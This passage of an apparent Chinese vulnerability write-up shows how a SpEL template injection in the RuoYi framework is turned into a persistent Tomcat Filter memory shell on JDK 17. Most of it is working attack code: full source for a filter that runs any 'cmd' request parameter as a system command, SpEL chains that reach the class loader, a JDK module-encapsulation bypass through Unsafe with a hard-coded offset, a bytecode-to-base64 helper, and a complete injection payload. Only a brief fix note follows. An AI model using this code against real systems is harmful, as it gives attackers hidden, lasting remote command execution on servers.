- **在若依中的应用**：黑客可能会将 Java Agent 注入到若依的核心类中。例如，直接修改若依的 `TokenService.java`（负责 JWT 校验的类）的字节码，或者修改 Tomcat 的 `ApplicationFilterChain` 字节码。这样不用新增任何路由或过滤器，只需在 HTTP 请求中带上特定特征，被修改的系统自带类就会悄悄执行系统命令。

这里我选择Tomcat的Filter内存马，并且由于我本地使用的jdk版本是17，所以这里借用unknown的内存马：

<https://github.com/un1novvn/Java-unser-utils-17/tree/master>

```java
//适用于jdk17+
package com.Memshell.tomcat;

import org.apache.catalina.Context;
import org.apache.catalina.core.ApplicationFilterConfig;
import org.apache.catalina.core.StandardContext;
import org.apache.catalina.loader.WebappClassLoaderBase;
import org.apache.catalina.webresources.StandardRoot;
import org.apache.tomcat.util.descriptor.web.FilterDef;
import org.apache.tomcat.util.descriptor.web.FilterMap;
import sun.reflect.ReflectionFactory;

import javax.servlet.*;
import java.io.IOException;
import java.io.PrintWriter;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Scanner;

public class FilterShell implements Filter {

    public static <T> T createWithConstructor(Class<T> classToInstantiate, Class<? super T> constructorClass, Class<?>[] consArgTypes, Object[] consArgs) throws Exception {
        Constructor<? super T> objCons = constructorClass.getDeclaredConstructor(consArgTypes);
        objCons.setAccessible(true);
        Constructor<?> sc = ReflectionFactory.getReflectionFactory().newConstructorForSerialization(classToInstantiate, objCons);
        sc.setAccessible(true);
        return (T) sc.newInstance(consArgs);
    }

    public static Field getField(final Class<?> clazz, final String fieldName) {
        Field field = null;
        try {
            field = clazz.getDeclaredField(fieldName);
            field.setAccessible(true);
        } catch (NoSuchFieldException ex) {
            if (clazz.getSuperclass() != null)
                field = getField(clazz.getSuperclass(), fieldName);
        }
        return field;
    }

    public static Object getFieldValue(Object obj,String fieldname) throws Exception{
        Field field = getField(obj.getClass(), fieldname);
        Object o = field.get(obj);
        return o;
    }
    public FilterShell() throws Exception {

        WebappClassLoaderBase webappClassLoaderBase = (WebappClassLoaderBase) Thread.currentThread().getContextClassLoader();
        StandardRoot resources = (StandardRoot) getFieldValue(webappClassLoaderBase, "resources");
        StandardContext context = (StandardContext) resources.getContext();

        String filterName = "fffff";

        //构造FilterMap
        FilterMap filterMap = new FilterMap();
        filterMap.setFilterName(filterName);
        filterMap.addURLPattern("/*");

        //构造FilterDef
        FilterDef filterDef = new FilterDef();
        filterDef.setFilterName(filterName);
        filterDef.setFilter(this);

        //通过反射机制获取构造器，然后创建对象
        ApplicationFilterConfig applicationFilterConfig = createWithConstructor(
            ApplicationFilterConfig.class, ApplicationFilterConfig.class,
            //形参类型
            new Class[]{Context.class, FilterDef.class},
            //实参
            new Object[]{context, filterDef}
        );

        //获取到context里的filterConfigs，然后将applicationFilterConfig加入
        HashMap<String, ApplicationFilterConfig> filterConfigs = (HashMap<String, ApplicationFilterConfig> )getFieldValue(context, "filterConfigs");
        filterConfigs.put(filterName,applicationFilterConfig);

        context.addFilterDef(filterDef);
        context.addFilterMap(filterMap);

    }

    @Override
    public void init(FilterConfig filterConfig) throws ServletException {

    }

    @Override
    public void doFilter(ServletRequest request, ServletResponse response, FilterChain chain) throws IOException, ServletException {
        try {
            String arg0 = request.getParameter("cmd");
            if (arg0 != null) {
                PrintWriter writer = response.getWriter();
                String o = "";
                ProcessBuilder p;
                if (System.getProperty("os.name").toLowerCase().contains("win")) {
                    p = new ProcessBuilder(new String[]{"cmd.exe", "/c", arg0});
                } else {
                    p = new ProcessBuilder(new String[]{"/bin/sh", "-c", arg0});
                }

                Scanner c = (new Scanner(p.start().getInputStream())).useDelimiter("\\A");
                o = c.hasNext() ? c.next() : o;
                c.close();
                writer.write(o);
                writer.flush();
                writer.close();
            } else {
                chain.doFilter(request,response);
            }
        } catch (Exception var8) {
        }
    }

    @Override
    public void destroy() {

    }

}
```

### 攻击思路

获取当前上下文的 ClassLoader来加载base64解码后的恶意字节码。

### 获取当前上下文的 ClassLoader

在 SpEL 表达式中，我们可以通过链式调用（反射或者静态方法）来获取到当前的线程上下文类加载器，或者直接从 Request 对象中提取。

**方式 1：通过当前线程获取**

Web 容器在处理一个 HTTP 请求时，会把当前 Web 应用的 `WebAppClassLoader`绑定到处理这个请求的线程上。

```
T(java.lang.Thread).currentThread().getContextClassLoader()
```

- **优点**：不需要依赖 Spring 的特定类，只要是在 Web 请求线程内触发的 SpEL（绝大多数 Web 漏洞都是），就能稳定拿到当前应用的 ClassLoader。

**方式 2：通过 Spring 上下文获取（针对若依/Spring 框架）**

利用 Spring 提供的 `RequestContextHolder`获取当前的 Request，顺藤摸瓜拿到 ServletContext，进而拿到 ClassLoader。

```
T(org.springframework.web.context.request.RequestContextHolder).currentRequestAttributes().getRequest().getServletContext().getClassLoader()
```

- **优点**：非常稳定，百分百拿到的就是处理当前 Spring MVC 逻辑的那个最准确的类加载器。

**方式 3：通过已知加载的 Spring 类获取**

随便找一个肯定是由 `WebAppClassLoader`加载的 Spring 核心类，获取它的 ClassLoader。

```
T(org.springframework.web.servlet.DispatcherServlet).class.getClassLoader()
```

这里使用方式1：

```
#Thread_class=''.getClass().forName('java.lang.Thread'),
#ContextClassLoader=#MethodUtils.invokeStaticMethod(#Thread_class,'currentThread').getContextClassLoader(),
```

### 踩坑

#### setAccessible(true) (jdk<9)

拿到 ClassLoader后，因为`defineClass` 方法是`protected`修饰的， SpEL 不能直接调用 `protected` 方法。为了绕过这个限制，在 SpEL 中通常会结合反射和Unsafe类来强行调用。

```
// 利用反射，把 ClassLoader 里的 defineClass 方法强行设置为可访问（突破 protected 限制）
#defineClassMethod = T(java.lang.ClassLoader).getDeclaredMethod("defineClass", T(byte[]).class, int.class, int.class);
#defineClassMethod.setAccessible(true);
```

但是这个没成功，因为我当前jdk版本是17，报错`module java.base does not "opens java.lang" to unnamed module`。这是触发了**JDK 9+ 的模块化系统（Jigsaw）与强封装机制**。

- JVM 启动时，核心库（如 `java.lang`）被放在了 `java.base`这个模块中。
- 默认情况下，`java.base`模块 **不再向外部（包括恶意 SpEL 表达式所在的未命名模块）开放**它的内部 API 和非 public 成员。
- 当调用 `#defineClassMethod.setAccessible(true)`时，底层会触发 `checkCanSetAccessible`安全检查。JVM 发现有人试图破坏 `java.base`的封装，直接抛出 `InaccessibleObjectException`拒绝访问。

#### `Unsafe`类（jdk9+）

`Unsafe`类提供了直接操作内存级别的底层 API，并且由于大量底层框架（如 Spring、Netty）都严重依赖它，官方在模块化时“投鼠忌器”，把它放到了 `jdk.unsupported`模块中，并**默认对外开放**。

**绕过原理拆解：**

1. `setAccessible(true)`的底层源码，其实仅仅是把 `AccessibleObject`父类中的一个布尔类型属性 `override`赋值为 `true`。
2. 只要 `override == true`，Java 就会跳过所有的访问权限检查。
3. 既然 `setAccessible`被模块化系统拦截了，我们就用 `Unsafe`提供的方法，找到 `defineClassMethod`这个对象内存里的 `override`属性的**偏移量（Offset）**。
4. 然后通过 `Unsafe.putBoolean()`，直接在内存里把这个布尔值强行改成 `true`。

```java
// 1. 利用反射获取 sun.misc.Unsafe 的单例对象 theUnsafe
// 注意：sun.misc 包即使在高版本 JDK 中也是开放的，所以这里的 setAccessible 会成功
#unsafeClass = T(sun.misc.Unsafe),
#theUnsafeField = #unsafeClass.getDeclaredField('theUnsafe'),
#theUnsafeField.setAccessible(true),
#unsafe = #theUnsafeField.get(null),

// 2. 拿到我们想要的 defineClass 方法对象（复用你的逻辑）
#clazz = T(java.lang.ClassLoader),
#defineClassMethod = #clazz.getDeclaredMethod('defineClass', T(byte[]), T(Integer).TYPE, T(Integer).TYPE),

// 3. 核心黑魔法：获取 AccessibleObject 类中 override 属性的内存偏移量
#overrideField = T(java.lang.reflect.AccessibleObject).getDeclaredField('override'),
#offset = #unsafe.objectFieldOffset(#overrideField),

// 4. 绕过模块化系统，直接在内存中把 defineClassMethod 的 override 值改为 true
#unsafe.putBoolean(#defineClassMethod, #offset, true)

// #evilClass = #defineClassMethod.invoke(#classLoader, #byteCode, 0, #byteCode.length)
```

在jdk17调用unsafe类的到时候报错：`#overrideField=''.getClass().forName('java.lang.reflect.AccessibleObject').getDeclaredField('override')`

`java.lang.NoSuchFieldException: override`

- **现象**：`AccessibleObject`类里面明明有 `override`这个属性，但当你调用 `getDeclaredField("override")`时，JVM 内部的 `Reflection.filterFields`方法会进行拦截，强行把这个属性从结果列表中剔除。
- **结果**：拿不到这个 `Field`对象，自然就无法把它传给 `Unsafe.objectFieldOffset()`来获取内存偏移量。获取不到偏移量，修改内存的计划就泡汤了。

#### 盲狙内存偏移量

如果不能通过正常 API 算出 `override`的内存偏移量，那我们就**直接硬编码写死偏移量。**

这就涉及到了底层 JVM 的 Java 对象内存布局(JOL, Java Object Layout)。

我们来解剖一下 `Method`对象的内存结构：

1. **对象头**(Object Header)：在 64 位 JVM 中，默认开启了指针压缩（Compressed Oops）。对象头固定占用 **12 个字节**。
2. **父类属性**：排在对象头后面的，是最高级父类的属性。`Method`继承自 `Executable`，`Executable`继承自 `AccessibleObject`。而 `AccessibleObject`里面唯一的、也是最先排列的属性，就是 `boolean override`。
3. **结论**：`override`属性在内存中的物理位置是完全固定的，**它永远紧贴在对象头之后，偏移量精确等于 12。**

```java
// 1. 获取 Unsafe 对象
#unsafeClass = T(sun.misc.Unsafe),
#theUnsafeField = #unsafeClass.getDeclaredField('theUnsafe'),
#theUnsafeField.setAccessible(true),
#unsafe = #theUnsafeField.get(null),

// 2. 拿到受保护的 defineClass 方法
#clazz = T(java.lang.ClassLoader),
#defineClassMethod = #clazz.getDeclaredMethod('defineClass', T(byte[]), T(Integer).TYPE, T(Integer).TYPE),

// 3. 终极黑魔法：直接盲写内存偏移量 12
// (如果目标 JVM 没开启指针压缩，偏移量是 16。实战中盲狙 12 能覆盖 99% 的 64位环境)
#unsafe.putBoolean(#defineClassMethod, 12, true),

// 4. 现在可以执行了
#evilClass = #defineClassMethod.invoke(#classLoader, #byteCode, 0, #byteCode.length)
```

### poc

以下代码把恶意类字节码转化成base64输出。

```java
import com.Memshell.tomcat.FilterShell;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.util.Base64;

public class ClassToBase64 {
    public static void main(String[] args) {
        try {
            // 1. 获取目标类的 Class 对象
            Class<?> clazz = FilterShell.class;

            // 2. 将类名转换为对应的 .class 文件路径名格式
            String className = clazz.getSimpleName() + ".class";

            // 3. 通过当前类的 ClassLoader 以流的形式读取字节码
            InputStream inputStream = clazz.getResourceAsStream(className);

            if (inputStream == null) {
                System.out.println("找不到类的字节码");
                return;
            }

            // 4. 将 InputStream 读入字节数组
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buffer = new byte[1024];
            int len;
            while ((len = inputStream.read(buffer)) != -1) {
                baos.write(buffer, 0, len);
            }
            inputStream.close();

            // 5. 获取完整的字节码字节数组
            byte[] classBytes = baos.toByteArray();

            // 6. Base64 编码
            String base64Class = Base64.getEncoder().encodeToString(classBytes);

            System.out.println("类的字节码 Base64 编码为:");
            System.out.println(base64Class);

        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
```

然后url编码后嵌入下面的poc中：

```java
$__|{#response.getWriter().print({
#MethodUtils="".getClass().forName('org.apache.commons.lang3.reflect.MethodUtils').newInstance(),
#evilClass_bytes=''.getClass().forName('java.util.Base64').getDecoder().decode('base64编码，url编码后的恶意字节码'),

#Thread_class=''.getClass().forName('java.lang.Thread'),
#ContextClassLoader=#MethodUtils.invokeStaticMethod(#Thread_class,'currentThread').getContextClassLoader(),

#unsafeClass=''.getClass().forName('sun.misc.Unsafe'),
#theUnsafeField=#unsafeClass.getDeclaredField('theUnsafe'),
#theUnsafeField.setAccessible(true),
#unsafe=#theUnsafeField.get(null),

#ClassLoader=''.getClass().forName('java.lang.ClassLoader'),
#defineClassMethod=#MethodUtils.invokeMethod(#ClassLoader,'getDeclaredMethod',{'defineClass',''.getClass().forName('[B'),1.TYPE,1.TYPE}),

#unsafe.putBoolean(#defineClassMethod, 12, true),

#evilClass=#defineClassMethod.invoke(#ContextClassLoader, #evilClass_bytes, 0, #evilClass_bytes.length),
#evilClass.newInstance()
})}|__
```

![](./images/21.webp)

![](./images/22.webp)

## 漏洞修复

在4.8.3版本中，模版名称固定，用户不可控。

```java
@RequiresPermissions("monitor:cache:view")
@PostMapping("/getNames")
public String getCacheNames(ModelMap mmap)
{
    mmap.put("cacheNames", cacheService.getCacheNames());
    return prefix + "/cache::fragment-cache-names";
}

@RequiresPermissions("monitor:cache:view")
@PostMapping("/getKeys")
public String getCacheKeys(String cacheName, ModelMap mmap)
{
    mmap.put("cacheName", cacheName);
    mmap.put("cacheKeys", cacheService.getCacheKeys(cacheName));
    return prefix + "/cache::fragment-cache-kyes";
}

@RequiresPermissions("monitor:cache:view")
@PostMapping("/getValue")
public String getCacheValue(String cacheName, String cacheKey, ModelMap mmap)
{
    mmap.put("cacheName", cacheName);
    mmap.put("cacheKey", cacheKey);
    mmap.put("cacheValue", cacheService.getCacheValue(cacheName, cacheKey));
    return prefix + "/cache::fragment-cache-value";
}
```
